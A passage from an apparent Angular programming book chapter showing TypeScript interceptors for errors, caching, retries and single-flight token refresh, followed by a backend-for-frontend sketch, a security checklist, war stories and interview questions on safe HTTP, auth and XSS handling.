const TOAST_KINDS = new Set<ApiErrorKind>(['offline', 'timeout', 'rate-limited', 'server']);

export const errorInterceptor: HttpInterceptorFn = (req, next) => {
  const notifier = inject(Notifier);
  const router = inject(Router);

  return next(req).pipe(
    catchError((err: unknown) => {
      const error = toApiError(err, req.context.get(TRACE_ID));
      if (error.kind === 'unauthenticated') {
        void router.navigate(['/sign-in'], { queryParams: { returnUrl: router.url } });
      } else if (TOAST_KINDS.has(error.kind) && !req.context.get(SILENT_ERRORS)) {
        notifier.error(error.kind === 'offline'
          ? 'You seem to be offline. Check your connection and try again.'
          : `Something went wrong on our side. Ref ${error.reference}`);
      }
      return throwError(() => error);
    }),
  );
};
```

**`src/app/core/http/http-cache.ts`**

```ts
import { HttpEvent, HttpResponse } from '@angular/common/http';
import { Injectable } from '@angular/core';
import { Observable } from 'rxjs';

@Injectable({ providedIn: 'root' })
export class HttpCache {
  private readonly entries = new Map<string, { response: HttpResponse<unknown>; expiresAt: number }>();
  readonly inFlight = new Map<string, Observable<HttpEvent<unknown>>>();

  read(key: string): HttpResponse<unknown> | null {
    const entry = this.entries.get(key);
    if (!entry || entry.expiresAt <= Date.now()) {
      this.entries.delete(key);
      return null;
    }
    return entry.response.clone({ body: structuredClone(entry.response.body) });   // callers can't corrupt it
  }

  write(key: string, response: HttpResponse<unknown>, ttlMs: number): void {
    this.entries.delete(key);
    this.entries.set(key, { response, expiresAt: Date.now() + ttlMs });
    const oldest = this.entries.keys().next().value;            // Map keeps insertion order
    if (this.entries.size > 200 && oldest !== undefined) this.entries.delete(oldest);
  }

  invalidate(pathPrefix: string): void {
    for (const key of [...this.entries.keys()]) if (key.startsWith(pathPrefix)) this.entries.delete(key);
  }

  /** On sign-out and language change. */
  clear(): void {
    this.entries.clear();
    this.inFlight.clear();
  }
}
```

**`src/app/core/http/cache-interceptor.ts`**

```ts
import { HttpInterceptorFn, HttpResponse } from '@angular/common/http';
import { inject } from '@angular/core';
import { finalize, of, share, tap } from 'rxjs';
import { CACHE_TTL_MS } from './http-context';
import { HttpCache } from './http-cache';

/** "/api/cart/lines/42?x=1" becomes "/api/cart". Relative URLs only: we're behind the BFF. */
const family = (url: string) => url.split('?')[0].split('/').slice(0, 3).join('/');

export const cacheInterceptor: HttpInterceptorFn = (req, next) => {
  const cache = inject(HttpCache);
  if (req.method === 'HEAD' || req.method === 'OPTIONS') return next(req);
  if (req.method !== 'GET') {                                   // a successful write invalidates reads
    return next(req).pipe(tap((e) => {
      if (e instanceof HttpResponse && e.ok) cache.invalidate(family(req.url));
    }));
  }

  const ttl = req.context.get(CACHE_TTL_MS);
  if (ttl <= 0) return next(req);
  const key = req.urlWithParams;
  const hit = cache.read(key);
  if (hit) return of(hit);
  const flying = cache.inFlight.get(key);
  if (flying) return flying;                                    // join the call already in the air

  const shared$ = next(req).pipe(
    tap((e) => {
      if (e instanceof HttpResponse && e.ok) cache.write(key, e, ttl);
    }),
    finalize(() => cache.inFlight.delete(key)),
    share(),
  );
  cache.inFlight.set(key, shared$);
  return shared$;
};
```

**`src/app/core/http/retry-interceptor.ts`**

```ts
import { HttpErrorResponse, HttpInterceptorFn } from '@angular/common/http';
import { TimeoutError, retry, throwError, timeout, timer } from 'rxjs';
import { RETRY_ATTEMPTS, TIMEOUT_MS } from './http-context';

const IDEMPOTENT = new Set(['GET', 'HEAD', 'OPTIONS']);
const RETRYABLE = new Set([0, 408, 429, 502, 503, 504]);
const MAX_MS = 5_000;

function retryAfterMs(err: unknown): number | null {
  const header = err instanceof HttpErrorResponse ? err.headers.get('Retry-After') : null;
  if (!header) return null;
  const seconds = Number(header);                               // "5" or an HTTP date
  return Number.isFinite(seconds) ? seconds * 1000 : Math.max(0, Date.parse(header) - Date.now()) || null;
}

export const retryInterceptor: HttpInterceptorFn = (req, next) => {
  // next() is cold: each retry re-subscribes, so auth below us runs again with the newest token.
  const attempt$ = next(req).pipe(timeout(req.context.get(TIMEOUT_MS)));
  if (!IDEMPOTENT.has(req.method)) return attempt$;             // writes are never retried here

  return attempt$.pipe(
    retry({
      count: req.context.get(RETRY_ATTEMPTS),
      delay: (err: unknown, attempt: number) => {
        const transient = err instanceof TimeoutError || (err instanceof HttpErrorResponse && RETRYABLE.has(err.status));
        if (!transient) return throwError(() => err);
        const ceiling = Math.min(MAX_MS, 300 * 2 ** (attempt - 1));
        return timer(Math.min(retryAfterMs(err) ?? Math.random() * ceiling, MAX_MS));   // full jitter
      },
    }),
  );
};
```

**`src/app/core/auth/auth-session.ts`**

```ts
import { isPlatformBrowser } from '@angular/common';
import { HttpClient, HttpContext } from '@angular/common/http';
import { Injectable, PLATFORM_ID, inject, signal } from '@angular/core';
import { Observable, Subscription, finalize, map, shareReplay, switchMap, tap, timer } from 'rxjs';
import { HttpCache } from '../http/http-cache';
import { SKIP_AUTH } from '../http/http-context';

/** Access token in memory only; the refresh token is an HttpOnly cookie scoped to /auth. */
@Injectable({ providedIn: 'root' })
export class AuthSession {
  private readonly http = inject(HttpClient);
  private readonly cache = inject(HttpCache);
  private readonly isBrowser = isPlatformBrowser(inject(PLATFORM_ID));
  private readonly token = signal<string | null>(null);
  private refreshInFlight$: Observable<string> | null = null;
  private proactive: Subscription | null = null;

  readonly accessToken = this.token.asReadonly();

  /** Single flight: every caller during a refresh shares the same request. */
  refresh(): Observable<string> {
    this.refreshInFlight$ ??= this.http
      .post<{ accessToken: string; expiresIn: number }>('/auth/refresh', null, {
        context: new HttpContext().set(SKIP_AUTH, true),
      })
      .pipe(
        tap(({ accessToken, expiresIn }) => {
          this.token.set(accessToken);
          this.scheduleProactiveRefresh(expiresIn);
        }),
        map(({ accessToken }) => accessToken),
        finalize(() => (this.refreshInFlight$ = null)),
        shareReplay({ bufferSize: 1, refCount: false }),
      );
    return this.refreshInFlight$;
  }

  signOut(): void {
    this.proactive?.unsubscribe();
    this.token.set(null);
    this.cache.clear();                                         // shared PCs: leave nothing behind
  }

  /** Refresh a minute early so most users never see a 401. Never on the server. */
  private scheduleProactiveRefresh(expiresInSeconds: number): void {
    if (!this.isBrowser) return;
    this.proactive?.unsubscribe();
    this.proactive = timer(Math.max(0, (expiresInSeconds - 60) * 1000))
      .pipe(switchMap(() => this.refresh()))
      .subscribe({ error: () => this.signOut() });
  }
}
```

**`src/app/core/http/auth-interceptor.ts`**

```ts
import { HttpErrorResponse, HttpInterceptorFn, HttpRequest } from '@angular/common/http';
import { inject } from '@angular/core';
import { catchError, of, switchMap, throwError } from 'rxjs';
import { AuthSession } from '../auth/auth-session';
import { FIRST_PARTY_ORIGINS, isFirstParty } from './first-party';
import { SKIP_AUTH } from './http-context';

const withBearer = (req: HttpRequest<unknown>, token: string | null) =>
  token ? req.clone({ setHeaders: { Authorization: `Bearer ${token}` } }) : req;

export const authInterceptor: HttpInterceptorFn = (req, next) => {
  if (req.context.get(SKIP_AUTH) || !isFirstParty(req.url, inject(FIRST_PARTY_ORIGINS))) {
    return next(req);                                           // never send our token elsewhere
  }
  const session = inject(AuthSession);
  const sentWith = session.accessToken();

  return next(withBearer(req, sentWith)).pipe(
    catchError((err: unknown) => {
      if (!(err instanceof HttpErrorResponse && err.status === 401)) return throwError(() => err);

      const current = session.accessToken();                    // a straggler? someone already refreshed
      const token$ = current !== null && current !== sentWith ? of(current) : session.refresh();
      return token$.pipe(
        catchError(() => {                                      // refresh failed: the session is over
          session.signOut();
          return throwError(() => err);
        }),
        switchMap((token) => next(withBearer(req, token))),     // downstream, so it can't loop
      );
    }),
  );
};
```

Together, `AuthSession` and `authInterceptor` move the access token through these states:

```mermaid
stateDiagram-v2
  [*] --> NoToken
  NoToken --> Refreshing: first 401
  Refreshing --> Refreshing: more 401s share the in-flight refresh
  Refreshing --> Active: refresh returns a token
  Refreshing --> SignedOut: refresh fails
  Active --> Refreshing: one minute before expiry
  Active --> Refreshing: 401 sent with the current token
  Active --> Active: straggler 401 replays with the current token
  Active --> SignedOut: signOut clears token and cache
  SignedOut --> [*]
```

**`src/app/app.config.ts`**

```ts
import { provideHttpClient, withInterceptors, withXsrfConfiguration } from '@angular/common/http';
import { ApplicationConfig } from '@angular/core';
import { provideClientHydration, withHttpTransferCacheOptions } from '@angular/platform-browser';
import { provideRouter, withComponentInputBinding } from '@angular/router';
import { routes } from './app.routes';
import { authInterceptor } from './core/http/auth-interceptor';
import { cacheInterceptor } from './core/http/cache-interceptor';
import { correlationInterceptor } from './core/http/correlation-interceptor';
import { errorInterceptor } from './core/http/error-interceptor';
import { retryInterceptor } from './core/http/retry-interceptor';

const PERSONAL = ['/api/me', '/api/cart', '/api/orders'];

export const appConfig: ApplicationConfig = {
  providers: [
    provideRouter(routes, withComponentInputBinding()),
    provideHttpClient(                                          // no withFetch(): fetch is the v22 default
      withInterceptors([
        correlationInterceptor,   // first out, last back: every request gets a trace ID
        errorInterceptor,         // sees only the final outcome, after retries and refresh
        cacheInterceptor,         // a hit skips everything below
        retryInterceptor,         // each attempt re-runs auth, so retries get fresh tokens
        authInterceptor,          // nearest the network
      ]),
      withXsrfConfiguration({ cookieName: 'XSRF-TOKEN', headerName: 'X-XSRF-TOKEN' }),
    ),
    provideClientHydration(                                     // incremental hydration is on by default in v22
      withHttpTransferCacheOptions({ filter: (req) => !PERSONAL.some((p) => req.url.startsWith(p)) }),
    ),
  ],
};
```

**`src/app/catalog/product-api.ts`**

```ts
import { HttpClient, HttpContext, HttpParams } from '@angular/common/http';
import { Injectable, inject } from '@angular/core';
import { Observable } from 'rxjs';
import { CACHE_TTL_MS, SILENT_ERRORS } from '../core/http/http-context';

export interface Product {
  readonly id: string; readonly slug: string; readonly name: string; readonly price: number;
  readonly currency: string; readonly stock: number; readonly descriptionHtml: string; readonly etag: string;
}
export interface Page<T> { readonly items: readonly T[]; readonly page: number; readonly total: number; }
export interface ProductQuery { readonly category?: string; readonly q?: string; readonly sort?: string; readonly page?: number; }

@Injectable({ providedIn: 'root' })
export class ProductApi {
  private readonly http = inject(HttpClient);
  private readonly base = '/api/catalog/products';

  /** Listings change slowly and many widgets ask at once: cache for 30 s. */
  search(query: ProductQuery): Observable<Page<Product>> {
    let params = new HttpParams();                              // immutable: always reassign
    for (const [key, value] of Object.entries(query)) {
      if (value !== undefined && value !== '') params = params.set(key, String(value));
    }
    return this.http.get<Page<Product>>(this.base, { params, context: new HttpContext().set(CACHE_TTL_MS, 30_000) });
  }

  /** Never cached here: price and stock must be fresh. */
  bySlug(slug: string): Observable<Product> {
    return this.http.get<Product>(`${this.base}/${encodeURIComponent(slug)}`);
  }

  /** A 412 means someone else changed it first; the form shows its own message. */
  updatePrice(product: Product, price: number): Observable<Product> {
    return this.http.patch<Product>(`${this.base}/${product.id}`, { price }, {
      headers: { 'If-Match': product.etag },
      context: new HttpContext().set(SILENT_ERRORS, true),
    });
  }
}
```

**`src/app/catalog/product-page.ts`**: a read with `httpResource`, an error reference, and seller HTML bound only through the sanitiser.

```ts
import { CurrencyPipe } from '@angular/common';
import { httpResource } from '@angular/common/http';
import { Component, input } from '@angular/core';
import { ApiError } from '../core/http/api-error';
import { Product } from './product-api';

@Component({
  selector: 'qc-product-page',
  imports: [CurrencyPipe],
  template: `
    @if (product.hasValue()) {
      @let p = product.value();
      <h1>{{ p.name }}</h1>
      <p class="price">{{ p.price | currency: p.currency }}</p>
      <div class="prose" [innerHTML]="p.descriptionHtml"></div>
    } @else if (product.error()) {
      <p role="alert">We couldn't load this product. Ref {{ ref() }}</p>
      <button type="button" (click)="product.reload()">Try again</button>
    } @else {
      <p aria-busy="true">Loading…</p>
    }
  `,
})
export class ProductPage {
  readonly slug = input.required<string>();                     // from the route, via input binding
  protected readonly product = httpResource<Product>(() => `/api/catalog/products/${encodeURIComponent(this.slug())}`);
  protected ref(): string {
    const error = this.product.error();
    return error instanceof ApiError ? error.reference : '';
  }
}
```

> **Try this yourself:** Write a Vitest test with `provideHttpClientTesting()`: fire three `GET`s, flush a 401 to each with `HttpTestingController.match()`, then assert `expectOne('/auth/refresh')` (exactly one refresh) and that all three replays carry the new `Authorization` header. It's the best regression test you'll ever write for this interceptor ([Chapter 14](#ng-testing)).

### A small BFF sketch

The Admin BFF is Vivek's ASP.NET Core code, but it changes what Angular must do: **nothing token-related at all.** In outline (check the Microsoft.Identity.Web, YARP and antiforgery docs for your versions):

- **Sign-in:** `AddMicrosoftIdentityWebAppAuthentication(...)` runs the OIDC code flow with Entra ID; `EnableTokenAcquisitionToCallDownstreamApi()` with a distributed token cache keeps tokens **on the server**.
- **Session cookie:** `HttpOnly`, `Secure`, `SameSite=Lax`, never `None`.
- **Proxy:** YARP forwards `/api/*` to the real APIs, with a transform that acquires a token for the signed-in user and sets `Authorization`.
- **XSRF:** `AddAntiforgery(o => o.HeaderName = "X-XSRF-TOKEN")`; `GET`s write the request token into a readable `XSRF-TOKEN` cookie, and writes failing `IsRequestValidAsync` are rejected.
- **Same origin:** `MapFallbackToFile("index.html")` serves the Angular app; on Azure, a Static Web Apps linked backend or Front Door routing can put both behind one hostname ([Chapter 16](#ng-azure-deploy)).

Angular then needs no `AuthSession`, no refresh queue and no `Authorization` header. A 401 just means "sign in again", so API routes should answer 401 rather than redirect.

### Production guardrails

- [ ] **One interceptor array**, ordered and commented: correlation, error, cache, retry, auth.
- [ ] **No `withFetch()`** in v22 code; `withXhr()` only for upload progress.
- [ ] **No tokens in `localStorage`**: memory for short-lived access tokens at most, a BFF cookie by default.
- [ ] **Single-flight refresh** handles stragglers and refresh failure, with a test proving one refresh for N 401s.
- [ ] **Tokens and `traceparent` only to first-party URLs**; one owner for `traceparent`; a reference on every user-facing error.
- [ ] **Retries only for idempotent methods** and transient failures, with backoff, jitter, `Retry-After` and a cap.
- [ ] **A timeout on every request.**
- [ ] **Caching is opt-in**, never for checkout prices or stock, and cleared on sign-out and language change.
- [ ] **The transfer cache filters personal endpoints**; personal HTML is `Cache-Control: private, no-store`.
- [ ] **No `bypassSecurityTrust...` on user content** (lint-enforced), no raw `innerHTML` writes, third-party widgets reviewed, and user HTML sanitised on the server too.
- [ ] **CSP enforced** (nonce for SSR, hashes for static) after a report-only period; **Trusted Types** on Admin.
- [ ] **Cookie-authenticated APIs** use `SameSite=Lax` or `Strict`, validated XSRF tokens and relative URLs.
- [ ] **`npm ci` with a committed lockfile** and `npm audit` in CI.

## War stories

> **Production war story:** *The retry that placed two orders.* A well-known mobile-commerce pattern: an app retries every request on timeout. On a slow network `POST /orders` succeeds but the response is lost, so the app places a second order and customers see two charges. **Lesson:** retry only idempotent requests, and give unavoidable write retries an idempotency key. Yash's PR was blocked for exactly this, and he now explains the rule to new joiners.

> **Production war story:** *The correlation that vanished.* After QuickCart's v22 upgrade, Chetan sees browser dependency calls in Application Insights almost disappear. The browser SDK had been set up years ago to track XHR with fetch tracking off, and Angular now uses fetch by default. Nothing errored; telemetry just stopped. **Lesson:** after changing the HTTP backend, check telemetry settings and the network tab. QuickCart's own `traceparent` interceptor kept traces joined throughout, a good reason to own the first hop yourself.

> **Production war story:** *The cache that showed someone else's account.* During a holiday sale, a large online games store changed its caching configuration while fending off a traffic flood, and account pages with other people's details were served to the wrong visitors. **Lesson:** never cache personal data at a shared layer. In Angular SSR, filter personal endpoints out of the transfer cache and mark personal HTML `private, no-store`.

## Interview corner

**Q: In what order do functional interceptors run?**
Array order on the way out, reverse on the way back. Wrapping concerns go first; per-attempt concerns (auth) go last so retries get fresh tokens. More in the [Tier 2 bank](#ng-interview-tier2).

**Q: Twenty requests get a 401 at once. How do you avoid twenty refreshes?**
Keep one in-flight refresh observable (`shareReplay` with `refCount: false`, cleared in `finalize`) for every caller, replay through `next()` with the new token, compare tokens to handle stragglers, and sign out if the refresh fails. A favourite live-coding task: see the [practical bank](#ng-interview-practical).

**Q: Where should a single-page app keep tokens?**
Ideally nowhere: a BFF keeps them server-side and the browser holds an `HttpOnly`, `Secure`, `SameSite` cookie, protected by XSRF tokens. Otherwise, code flow with PKCE and short-lived access tokens in memory, never `localStorage`. See the [Tier 3 bank](#ng-interview-tier3).

**Q: Does Angular protect you from XSS automatically?**
Mostly: interpolation escapes, and HTML, URL and resource-URL bindings are sanitised by context. But `bypassSecurityTrust...` turns it off, and `nativeElement.innerHTML`, `Renderer2.setProperty` and third-party widgets go around it. Add server sanitising, CSP and Trusted Types. See the [Tier 1 bank](#ng-interview-tier1).

**Q: When is it safe to retry an HTTP request?**
When the method is idempotent (or has an idempotency key) *and* the failure is plausibly transient. Use exponential backoff with jitter, honour `Retry-After`, cap attempts, and retry in one layer only.

## Key takeaways

1. **One chain, one array.** Interceptors run in array order out and in reverse back; order is architecture.
2. **Fetch is the v22 default.** Delete `withFetch()`; use `withXhr()` only for upload progress.
3. **`HttpContextToken` is the per-request switch** that never leaves the browser.
4. **Refresh tokens single-flight**, handling stragglers and failure.
5. **Errors need names and numbers**: one `ApiError` type, and a trace reference for every user.
6. **Start the trace in the browser** with `traceparent`, first-party only.
7. **Retry only what's safe to repeat**, with backoff, jitter, timeouts and one retry layer.
8. **Cache on purpose**, and keep personal data out of shared caches and the transfer cache.
9. **Angular sanitises; don't bypass it.** Sanitise on the server, then add CSP and Trusted Types.
10. **XSRF protects cookies, and XSS beats XSRF.** Fix injection first.
11. **The best token is one the browser never holds.** BFF by default; MSAL Angular when there's no server.

Next: the HTTP layer is solid, but the cart badge says 2, the cart page says 3 and the mini-cart says 1. On to [Chapter 10: State management architecture](#ng-state).

## Sources

- angular.dev, **HTTP client** guide (setup, requests, interceptors, testing): https://angular.dev/guide/http
- angular.dev, **Interceptors**: https://angular.dev/guide/http/interceptors
- angular.dev, **Security** (sanitisation, CSP, Trusted Types, XSRF): https://angular.dev/best-practices/security
- angular.dev, **Hydration** (HTTP transfer cache): https://angular.dev/guide/hydration
- angular.dev, **Server-side and hybrid rendering**: https://angular.dev/guide/ssr
- Angular blog (v22 release notes): https://blog.angular.dev/
- RxJS documentation (`retry`, `timeout`, `shareReplay`, `share`): https://rxjs.dev/
- IETF, **RFC 9457 Problem Details for HTTP APIs**: https://www.rfc-editor.org/rfc/rfc9457
- IETF, **RFC 7636 PKCE**: https://www.rfc-editor.org/rfc/rfc7636
- IETF, **RFC 9700 OAuth 2.0 Security Best Current Practice**: https://www.rfc-editor.org/rfc/rfc9700
- IETF, **OAuth 2.0 for Browser-Based Applications** (draft): https://datatracker.ietf.org/doc/draft-ietf-oauth-browser-based-apps/
- W3C, **Trace Context**: https://www.w3.org/TR/trace-context/
- MDN, **Content Security Policy**: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
- MDN, **Trusted Types API**: https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API
- MDN, **CORS**: https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS
- MDN, **Set-Cookie** (`HttpOnly`, `Secure`, `SameSite`): https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie
- OWASP, **CSRF Prevention Cheat Sheet**: https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html
- OWASP, **XSS Prevention Cheat Sheet**: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- Microsoft Learn, **Prevent CSRF attacks in ASP.NET Core**: https://learn.microsoft.com/aspnet/core/security/anti-request-forgery
- Microsoft Learn, **Handle errors in ASP.NET Core APIs** (ProblemDetails): https://learn.microsoft.com/aspnet/core/web-api/handle-errors
- Microsoft Learn, **Microsoft identity platform**: https://learn.microsoft.com/entra/identity-platform/
- MSAL for JavaScript (MSAL Browser and MSAL Angular): https://github.com/AzureAD/microsoft-authentication-library-for-js
- Microsoft Learn, **Application Insights JavaScript SDK**: https://learn.microsoft.com/azure/azure-monitor/app/javascript-sdk
- Microsoft Learn, **Configure Azure Static Web Apps**: https://learn.microsoft.com/azure/static-web-apps/configuration
- AWS Architecture Blog, **Exponential Backoff and Jitter**: https://aws.amazon.com/blogs/architecture/exponential-backoff-and-jitter/
- npm Docs, **npm audit** and **npm ci**: https://docs.npmjs.com/cli/commands/npm-audit and https://docs.npmjs.com/cli/commands/npm-ci
